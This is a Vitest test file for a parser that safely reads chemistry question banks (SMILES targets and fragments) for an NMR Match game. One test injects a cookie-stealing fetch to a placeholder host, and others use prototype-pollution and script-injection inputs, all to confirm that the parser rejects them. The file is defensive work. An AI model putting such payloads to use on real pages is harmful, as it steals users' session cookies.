import { describe, expect, it } from "vitest";
import { checkBeforeDeal, NODE_BUDGET } from "./fragmentCheck";
import { fragmentsForProblem } from "./fragments";
import { readDrawing } from "./molecule";
import { isSolved } from "./solved";
import { MAX_PROBLEMS, parseDeclarations, parseStructuresFile, StructuresFileError, TOTAL_CHECK_NODES, validateBeforeDeal } from "./structuresFile";
import { drawnDocument } from "./testMolecules";

/** The head of Mark's structures.js, as his fragment generator writes it. */
const MARK_FILE = `/**
 * =========================================================================
 * NMR Match — Question Bank & Structure-Associated Open-Valency Fragments
 * Updated by NMR Match Fragment Generator
 * =========================================================================
 */
const DEFAULT_PROBLEM_TIME_SEC = 20;
const TIMER_GRACE_PERIOD_SEC = 10;

const LEVELS = [
  {
    title: "Level 1: Foundations & Functional Groups",
    problems: [
      {
        name: "Ethyl Acetate",
        smiles: "CCOC(=O)C",
        hint: "Target: Ester (IHD = 1)",
        timeLimit: 20,
        fragments: [
          { name: "CH3 (1 open valency)", smiles: "C*", formula: "CH3", openValencies: 1 },
          { name: "CO (2 open valencies)", smiles: "C(*)(=O)*", formula: "CO", openValencies: 2 },
       ]
      },
      { name: "2-Butanone", smiles: "CCC(=O)C", hint: "Target: Simple Ketone (IHD = 1)", timeLimit: 20 },
      { name: 'Quoted \\'single\\' name', smiles: 'CCO' } // no hint or time limit
    ]
  },
];
`;

describe("structures.js parser", () => {
  it("reads Mark's file as data", () => {
    const bank = parseStructuresFile(MARK_FILE);
    expect(bank.defaultTimeSec).toBe(20);
    expect(bank.gracePeriodSec).toBe(10);
    expect(bank.levels).toHaveLength(1);
    const [acetate, butanone, ethanol] = bank.levels[0].problems;
    expect(bank.levels[0].title).toBe("Level 1: Foundations & Functional Groups");
    expect(acetate).toMatchObject({ name: "Ethyl Acetate", smiles: "CCOC(=O)C", timeLimit: 20 });
    expect(acetate.fragments).toEqual([
      { name: "CH3 (1 open valency)", smiles: "C*", formula: "CH3", openValencies: 1 },
      { name: "CO (2 open valencies)", smiles: "C(*)(=O)*", formula: "CO", openValencies: 2 }
    ]);
    expect(butanone.fragments).toBeUndefined();
    expect(ethanol).toEqual({ name: "Quoted 'single' name", smiles: "CCO", hint: "", timeLimit: 20, entry: "Level 1, problem 3" });
    // This head of his file keeps only two of Ethyl Acetate's six fragments: they cannot give the target, so
    // the problem is flagged (Draw mode only), its fragments kept as written.
    expect(acetate.fragmentsError).toBe("its fragments cannot be assembled into CCOC(=O)C: the fragments have too few C atoms for the target");
    expect(bank.notices).toEqual([`Level 1, problem 1 (Ethyl Acetate): ${acetate.fragmentsError}; it can be solved in Draw mode only.`]);
  });

  it("parses literals strictly: numbers, booleans, escapes, nesting, trailing commas", () => {
    const values = parseDeclarations(`let A = [1, -2.5, 3e2, .5, true, false, "a\\u00e9\\n", { 'k': [ ], x: {}, }, ]; var B = 'x'`);
    expect(values.get("A")).toEqual([1, -2.5, 300, 0.5, true, false, "aé\n", { k: [], x: {} }]);
    expect(values.get("B")).toBe("x");
    expect([...parseDeclarations("const A = 1\nconst B = [2] // trailing comment").entries()]).toEqual([["A", 1], ["B", [2]]]);
  });

  it("rejects a function call, with its position", () => {
    const malicious = MARK_FILE.replace(`hint: "Target: Simple Ketone (IHD = 1)"`, `hint: fetch("https://example.invalid/?" + document.cookie)`);
    expect(() => parseStructuresFile(malicious)).toThrow(StructuresFileError);
    expect(() => parseStructuresFile(malicious)).toThrow(/line 24, column \d+: unexpected 'fetch': only object, array, string, number, boolean and null literals/);
  });

  it("rejects statements, expressions and other non-literals", () => {
    const rejects: [string, RegExp][] = [
      [`alert(1); const LEVELS = [];`, /expected a const, let or var declaration or a window.NAME assignment, found 'alert'/],
      [`const LEVELS = [{ title: \`x\` }];`, /expected a literal, found '`'/],
      [`const LEVELS = [ (function(){})() ];`, /expected a literal, found '\('/],
      [`const LEVELS = [ 1 + 2 ];`, /expected ',' or '\]', found '\+'/],
      [`const LEVELS = [ x ];`, /unexpected 'x'/],
      [`const LEVELS = [ { get title() { return 1 } } ];`, /expected ':', found 'title'/],
      [`const LEVELS = [ { __proto__: {} } ];`, /'__proto__' is not allowed/],
      [`const LEVELS = [ /re/ ];`, /expected a literal, found '\/'/],
      [`const LEVELS = [1]; window.LEVELS = LEVELS;`, /unexpected 'LEVELS'/],
      [`window = 1;`, /expected '\.', found '='/],
      [`window.__proto__ = {};`, /'__proto__' is not allowed/],
      [`document.cookie = "x";`, /expected a const, let or var declaration or a window.NAME assignment, found 'document'/],
      [`const LEVELS = [1] const B = 2`, /expected ';' after the value of LEVELS/],
      [`const LEVELS = ["unterminated];`, /unterminated string/],
      [`const LEVELS = [1]; const LEVELS = [2];`, /declared twice/]
    ];
    for (const [source, message] of rejects) expect(() => parseDeclarations(source), source).toThrow(message);
  });

  it("refuses a file with no playable bank, and reports each bad entry while keeping the rest", () => {
    expect(() => parseStructuresFile("const DEFAULT_PROBLEM_TIME_SEC = 20;")).toThrow(/Could not find a question bank in the file/);
    expect(() => parseStructuresFile("const LEVELS = [];")).toThrow(/non-empty LEVELS array/);
    expect(() => parseStructuresFile(`const LEVELS = [{ title: "L", problems: [] }];`)).toThrow(/no problem in the file can be played/);
    expect(() => parseStructuresFile(`const LEVELS = [{ title: "L", problems: [{ name: "x", smiles: "C1CC" }] }];`)).toThrow(/no problem in the file can be played.*C1CC cannot be read/);
    // A time setting that is not a positive number is ignored with a notice, as his page ignores it.
    const zero = parseStructuresFile(`const DEFAULT_PROBLEM_TIME_SEC = 0; const LEVELS = [{ title: "L", problems: [{ name: "x", smiles: "CC" }] }];`);
    expect(zero.defaultTimeSec).toBeUndefined();
    expect(zero.notices).toEqual(["DEFAULT_PROBLEM_TIME_SEC 0 is not a positive number of seconds; it is ignored."]);
    const bank = parseStructuresFile(`const LEVELS = [
      { title: "L", problems: [
        { name: "no smiles" },
        { name: "unreadable", smiles: "C1CC" },
        { name: "bad fragment", smiles: "CC", fragments: [{ smiles: "C(*" }] },
        { name: "bad time", smiles: "CCO", timeLimit: -3 },
        { name: "good", smiles: "CCC", timeLimit: 12 }
      ] },
      { title: "empty", problems: [] }
    ];`);
    expect(bank.levels).toHaveLength(1);
    expect(bank.levels[0].problems.map(problem => problem.name)).toEqual(["bad fragment", "bad time", "good"]);
    const [badFragment, badTime, good] = bank.levels[0].problems;
    expect(badFragment.fragments).toEqual([{ smiles: "C(*" }]);
    expect(badFragment.fragmentsError).toMatch(/^fragment 1 SMILES C\(\* cannot be read/);
    expect(badTime.timeLimit).toBe(0);
    expect(good.timeLimit).toBe(12);
    expect(bank.notices).toEqual([
      "Level 1, problem 1 (no smiles): no SMILES; left out.",
      expect.stringMatching(/^Level 1, problem 2 \(unreadable\): target SMILES C1CC cannot be read \(.*\); left out\.$/),
      expect.stringMatching(/^Level 1, problem 3 \(bad fragment\): fragment 1 SMILES C\(\* cannot be read .*; it can be solved in Draw mode only\.$/),
      "Level 1, problem 4 (bad time): timeLimit -3 is not a positive number of seconds; the default time is used.",
      "Level 2 (empty): no problems; left out."
    ]);
  });
});

/** The head of Mark's v17 structures.js (pure JSON, his generator v14), two problems of it. */
const V17_JSON = `{
  "defaultTimeLimit": 30,
  "gracePeriod": 10,
  "levels": [
    {
      "title": "Level 1: Esters, Ethers & Ketones",
      "problems": [
        {
          "name": "1-Bromo-2-chloroethane",
          "smiles": "C(CBr)Cl",
          "hint": "Target: t (2H), t (2H)",
          "timeLimit": 30,
          "fragments": [
            { "name": "Fragment 1 (Anchor)", "smiles": "C(*)(*)", "formula": "CH2", "openValencies": 2 },
            { "name": "Fragment 2", "smiles": "C(*)(*)", "formula": "CH2", "openValencies": 2 },
            { "name": "Fragment 3", "smiles": "Br(*)", "formula": "Br", "openValencies": 1 },
            { "name": "Fragment 4", "smiles": "Cl(*)", "formula": "Cl", "openValencies": 1 },
            { "name": "Distractor Fragment", "smiles": "Cl(*)", "formula": "Cl", "openValencies": 1 }
          ]
        },
        {
          "name": "Ethyl Acetate",
          "smiles": "CCOC(=O)C",
          "hint": "Target: Ester (IHD = 1)",
          "fragments": [
            { "name": "Fragment 1 (Anchor)", "smiles": "C(*)(*)=O", "formula": "CO", "openValencies": 2 },
            { "name": "Fragment 2", "smiles": "C(*)", "formula": "CH3", "openValencies": 1 },
            { "name": "Fragment 3", "smiles": "C(*)(*)", "formula": "CH2", "openValencies": 2 },
            { "name": "Fragment 4", "smiles": "O(*)(*)", "formula": "O", "openValencies": 2 },
            { "name": "Fragment 5", "smiles": "C(*)", "formula": "CH3", "openValencies": 1 },
            { "name": "H", "smiles": "[H]*", "formula": "H", "openValencies": 1 }
          ]
        }
      ]
    }
  ]
}
`;

describe("v17 question banks (JSON, window.NMR_STRUCTURES, const NMR_STRUCTURES)", () => {
  const expectV17 = (bank: ReturnType<typeof parseStructuresFile>) => {
    expect(bank.defaultTimeSec).toBe(30);
    expect(bank.gracePeriodSec).toBe(10);
    expect(bank.notices).toEqual([]);
    expect(bank.levels.map(level => level.title)).toEqual(["Level 1: Esters, Ethers & Ketones"]);
    const [bromo, acetate] = bank.levels[0].problems;
    expect(bromo).toMatchObject({ name: "1-Bromo-2-chloroethane", smiles: "C(CBr)Cl", hint: "Target: t (2H), t (2H)", timeLimit: 30 });
    expect(bromo.fragments?.map(fragment => fragment.smiles)).toEqual(["C(*)(*)", "C(*)(*)", "Br(*)", "Cl(*)", "Cl(*)"]);
    expect(bromo.fragmentsError).toBeUndefined();
    // No timeLimit of its own: the bank's defaultTimeLimit.
    expect(acetate.timeLimit).toBe(30);
    expect(acetate.fragments?.at(-1)).toEqual({ name: "H", smiles: "[H]*", formula: "H", openValencies: 1 });
  };

  it("reads his JSON file, with or without a byte-order mark", () => {
    expectV17(parseStructuresFile(V17_JSON));
    expectV17(parseStructuresFile(`\uFEFF${V17_JSON}`));
  });

  it("reads the generator's JavaScript wrapper and a const declaration of the same object", () => {
    expectV17(parseStructuresFile(`// NMR Match Question Bank (auto-loaded via <script src="./structures.js"></script>)\nwindow.NMR_STRUCTURES = ${V17_JSON.trim()};\n`));
    expectV17(parseStructuresFile(`const NMR_STRUCTURES = ${V17_JSON.trim()}`));
  });

  it("refuses what is not a bank: invalid JSON, a bare array, the generator's single-problem file, bad time settings", () => {
    expect(() => parseStructuresFile(`{ "levels": [ }`)).toThrow(/not valid JSON/);
    expect(() => parseStructuresFile(`[{ "title": "L" }]`)).toThrow(/not a bare array/);
    expect(() => parseStructuresFile(`{ "name": "Ethanol", "smiles": "CCO", "hint": "", "timeLimit": 30, "fragments": [] }`)).toThrow(/single problem/);
    expect(() => parseStructuresFile(`{ "levels": [] }`)).toThrow(/non-empty 'levels' array/);
    // Bad time settings are ignored with a notice (his page ignores a non-number), never a reason to refuse the file.
    const text = parseStructuresFile(V17_JSON.replace(`"defaultTimeLimit": 30`, `"defaultTimeLimit": "30"`).replace(`"gracePeriod": 10`, `"gracePeriod": -1`));
    expect(text.defaultTimeSec).toBeUndefined();
    expect(text.gracePeriodSec).toBeUndefined();
    expect(text.notices).toEqual([
      `defaultTimeLimit "30" is not a positive number of seconds; it is ignored.`, "gracePeriod -1 is not a number of seconds; it is ignored."
    ]);
    expect(() => parseStructuresFile(`{ "__proto__": { "levels": [] } }`)).toThrow(/'__proto__' is not allowed/);
    expect(() => parseStructuresFile(`window.NMR_STRUCTURES = { levels: [{ title: "L", problems: [{ name: "x", smiles: fetch("/") }] }] };`)).toThrow(/unexpected 'fetch'/);
  });

  it("reads a JSON null as an absent value: a problem's null hint is no hint", () => {
    const bank = parseStructuresFile(`{ "gracePeriod": 0, "levels": [{ "title": "L", "problems": [{ "name": "Ethanol", "smiles": "CCO", "hint": null }] }] }`);
    expect(bank.gracePeriodSec).toBe(0);
    expect(bank.defaultTimeSec).toBeUndefined();
    expect(bank.levels[0].problems[0]).toEqual({ name: "Ethanol", smiles: "CCO", hint: "", timeLimit: 0, entry: "Level 1, problem 1" });
  });

  it("flags, without changing, fragments that cannot be assembled into their target", () => {
    const wrong = V17_JSON.replace(`"smiles": "Br(*)", "formula": "Br"`, `"smiles": "I(*)", "formula": "I"`);
    const bank = parseStructuresFile(wrong);
    const bromo = bank.levels[0].problems[0];
    expect(bromo.fragments?.[2]).toEqual({ name: "Fragment 3", smiles: "I(*)", formula: "I", openValencies: 1 });
    expect(bromo.fragmentsError).toBe("its fragments cannot be assembled into C(CBr)Cl: the fragments have too few Br atoms for the target");
    expect(bank.notices).toEqual([
      "Level 1, problem 1 (1-Bromo-2-chloroethane): its fragments cannot be assembled into C(CBr)Cl: the fragments have too few Br atoms for the target; it can be solved in Draw mode only."
    ]);
    // Bonds of the wrong order: a C=O target from a fragment set with only single open valences.
    const ketone = parseStructuresFile(`{ "levels": [{ "title": "L", "problems": [{ "name": "Acetone", "smiles": "CC(=O)C",
      "fragments": [{ "smiles": "C(*)(*)*" }, { "smiles": "O*" }, { "smiles": "C*" }, { "smiles": "C*" }] }] }] }`);
    expect(ketone.levels[0].problems[0].fragmentsError).toMatch(/cannot be assembled into CC\(=O\)C: no way of joining them gives the target/);
    // A stated count that disagrees with the SMILES is reported; the SMILES is what is used.
    const miscount = parseStructuresFile(V17_JSON.replace(`"smiles": "Br(*)", "formula": "Br", "openValencies": 1`, `"smiles": "Br(*)", "formula": "Br", "openValencies": 2`));
    expect(miscount.levels[0].problems[0].fragmentsError).toBeUndefined();
    expect(miscount.notices).toEqual(["Level 1, problem 1 (1-Bromo-2-chloroethane): fragment 3 (Br(*)) says 2 open valencies; its SMILES has 1, which is what is used."]);
  });
});

describe("targets read as strictly as ChemDraft's own SMILES import", () => {
  const bankOf = (problems: string) => `{ "levels": [{ "title": "L", "problems": [${problems}, { "name": "good", "smiles": "CCO" }] }] }`;

  it("leaves out a target the import refuses or OpenChemLib would read as something else, naming the problem", () => {
    const cases: [string, RegExp][] = [
      ["O=[N]=O", /would gain a hydrogen/],
      ["c1cccc1", /unpaired electron/],
      ["CC(", /Unclosed '\('/],
      ["CC((C)", /Unclosed '\('/],
      ["C()C", /Empty branch/],
      ["C*", /open valence/],
      ["C1CC", /dangling ring closure/]
    ];
    for (const [smiles, reason] of cases) {
      const bank = parseStructuresFile(bankOf(`{ "name": "bad", "smiles": ${JSON.stringify(smiles)} }`));
      expect(bank.levels[0].problems.map(problem => problem.name), smiles).toEqual(["good"]);
      expect(bank.notices, smiles).toHaveLength(1);
      expect(bank.notices[0], smiles).toMatch(new RegExp(`^Level 1, problem 1 \\(bad\\): target SMILES ${smiles.replace(/[()[\]*=]/g, ch => `\\${ch}`)} cannot be read \\(`));
      expect(bank.notices[0], smiles).toMatch(reason);
      expect(bank.notices[0], smiles).toMatch(/; left out\.$/);
    }
  });

  it("leaves out a problem that gives a property twice (JSON.parse would silently keep the last)", () => {
    const bank = parseStructuresFile(bankOf(`{ "name": "twice", "smiles": "CCN", "smiles": "CCC" }`));
    expect(bank.levels[0].problems.map(problem => problem.name)).toEqual(["good"]);
    expect(bank.notices).toEqual(["Level 1, problem 1 (twice): gives 'smiles' more than once, so which value is meant is unclear; left out."]);
    const fragment = parseStructuresFile(bankOf(`{ "name": "frag", "smiles": "CC", "fragments": [{ "smiles": "C*", "smiles": "C(*)(*)*" }, { "smiles": "C*" }] }`));
    expect(fragment.notices).toEqual(["Level 1, problem 1 (frag): gives 'smiles' more than once, so which value is meant is unclear; left out."]);
    expect(() => parseStructuresFile(`{ "levels": [], "levels": [{ "title": "L", "problems": [{ "name": "x", "smiles": "C" }] }] }`)).toThrow(/gives 'levels' more than once/);
  });

  it("flags a target of separate molecules as Draw-only (fragments make one molecule), which Draw mode can solve", () => {
    const bank = parseStructuresFile(bankOf(`{ "name": "two", "smiles": "C.C" }`));
    const [two] = bank.levels[0].problems;
    expect(two.fragmentsError).toBe("its target is several separate molecules, which fragments cannot be assembled into");
    expect(bank.notices).toEqual([`Level 1, problem 1 (two): ${two.fragmentsError}; it can be solved in Draw mode only.`]);
    // Draw mode reads every molecule on the page as one structure: two methanes are the answer.
    const read = readDrawing(drawnDocument(["C", "C"], []));
    expect(read.status).toBe("ready");
    expect(isSolved("C.C", read.structure)).toBe(true);
  });
});

describe("bad entries skip only themselves", () => {
  it("skips a null problem or a null fragment with a notice, and flags a fragment with no SMILES without shortening the list silently", () => {
    const bank = parseStructuresFile(`{ "levels": [{ "title": "L", "problems": [
      null,
      { "name": "Ethane", "smiles": "CC", "fragments": [{ "smiles": "C(*)(*)*" }, null, { "smiles": "C(*)(*)*" }] },
      { "name": "Gap", "smiles": "CC", "fragments": [{ "smiles": "C(*)(*)*" }, { "name": "no smiles" }, { "smiles": "C(*)(*)*" }] }
    ] }] }`);
    expect(bank.levels[0].problems.map(problem => problem.name)).toEqual(["Ethane", "Gap"]);
    const [ethane, gap] = bank.levels[0].problems;
    expect(ethane.fragments?.map(fragment => fragment.smiles)).toEqual(["C(*)(*)*", "C(*)(*)*"]);
    expect(ethane.fragmentsError).toBeUndefined();
    expect(gap.fragmentsError).toBe("fragment 2 has no SMILES");
    expect(bank.notices).toEqual([
      "Level 1, problem 1: null; left out.",
      "Level 1, problem 2 (Ethane): fragment 2 is null; skipped.",
      "Level 1, problem 3 (Gap): fragment 2 has no SMILES; it can be solved in Draw mode only."
    ]);
  });

  it("takes only a neutral [H]* or [H][*] as a hydrogen fragment; a malformed or charged open valence is refused", () => {
    const bank = parseStructuresFile(`{ "levels": [{ "title": "L", "problems": [
      { "name": "ok", "smiles": "C", "fragments": [{ "smiles": "C(*)(*)*" }, { "smiles": "[H][*]" }, { "smiles": "[H]*" }] },
      { "name": "oops", "smiles": "C", "fragments": [{ "smiles": "C(*)(*)*" }, { "smiles": "[H][*oops]" }] },
      { "name": "charged", "smiles": "C", "fragments": [{ "smiles": "C(*)(*)*" }, { "smiles": "[H][*+]" }] }
    ] }] }`);
    const [ok, oops, charged] = bank.levels[0].problems;
    expect(ok.fragmentsError).toBeUndefined();
    expect(oops.fragmentsError).toMatch(/^fragment 2 SMILES \[H\]\[\*oops\] cannot be read \(\[\*oops\] .* is not an open valence/);
    expect(charged.fragmentsError).toMatch(/^fragment 2 SMILES \[H\]\[\*\+\] cannot be read \(\[\*\+\] .* is not an open valence/);
    expect(bank.notices).toHaveLength(2);
  });
});

describe("reading a file in bounded time", () => {
  // A ketone from pieces with only single open valences: only the search can tell.
  const wrongPieces = (index: number) => `{ "name": "P${index}", "smiles": "CC(=O)C", "fragments": [{ "smiles": "C(*)(*)*" }, { "smiles": "O*" }, { "smiles": "C*" }, { "smiles": "C*" }] }`;
  const anthracene = (index: number) => `{ "name": "A${index}", "smiles": "c1ccc2cc3ccccc3cc2c1", "fragments": [${
    [...Array<string>(4).fill("C(=*)(*)*"), ...Array<string>(10).fill("C(=*)*")].map(smiles => `{ "smiles": "${smiles}" }`).join(", ")}] }`;

  it("shares one node budget among the file's fragment checks; what does not fit is checked when dealt", () => {
    const source = `{ "levels": [{ "title": "L", "problems": [${[anthracene(1), anthracene(2), wrongPieces(3)].join(", ")}] }] }`;
    const full = parseStructuresFile(source);
    expect(full.levels[0].problems.map(problem => problem.fragmentsError ?? null)).toEqual([null, null, expect.stringMatching(/cannot be assembled/)]);
    // A budget the first check alone uses up: the rest are left unflagged and deferred to the deal, with one notice.
    const bounded = parseStructuresFile(source, { checkNodes: 60 });
    expect(bounded.levels[0].problems.map(problem => problem.fragmentsError ?? null)).toEqual([null, null, null]);
    expect(bounded.notices).toEqual(["The fragments of 3 problems were not checked when the file was read (it would take too long); each is checked when it is dealt."]);
    // With no time to spend nothing is read or checked while the file is read, nothing is flagged: each
    // target is read when it is dealt (validateBeforeDeal), and its fragments checked then.
    const timed = parseStructuresFile(source, { checkMs: 0 });
    expect(timed.levels[0].problems.map(problem => [problem.fragmentsError ?? null, problem.targetUnchecked])).toEqual([[null, true], [null, true], [null, true]]);
    expect(timed.notices).toEqual([
      "The targets of 3 problems were not read when the file was read (it would take too long); each is read when it is dealt, and skipped then if it cannot be."
    ]);
    for (const problem of timed.levels[0].problems) expect(validateBeforeDeal(problem)).toBeUndefined();
    expect(timed.levels[0].problems.map(problem => [problem.fragmentsError ?? null, problem.targetUnchecked])).toEqual([[null, undefined], [null, undefined], [null, undefined]]);
    // The deal-time check flags the wrong set then (checkBeforeDeal), and passes the anthracene.
    const [a1, , p3] = bounded.levels[0].problems;
    expect(checkBeforeDeal(a1.smiles, fragmentsForProblem(a1))).toEqual({ status: "buildable" });
    expect(checkBeforeDeal(p3.smiles, fragmentsForProblem(p3)).status).toBe("unbuildable");
  });

  it("reads at most its problem cap, with a notice", () => {
    const source = `{ "levels": [{ "title": "L", "problems": [${Array.from({ length: 5 }, (_, index) => `{ "name": "E${index}", "smiles": "CC" }`).join(", ")}] }] }`;
    const bank = parseStructuresFile(source, { problems: 3 });
    expect(bank.levels[0].problems.map(problem => problem.name)).toEqual(["E0", "E1", "E2"]);
    expect(bank.notices).toEqual(["The file has more than 3 problems: only the first 3 are used; 2 more were left out."]);
    expect(MAX_PROBLEMS).toBeGreaterThanOrEqual(100);
    expect(TOTAL_CHECK_NODES).toBeGreaterThanOrEqual(NODE_BUDGET);
  });
});
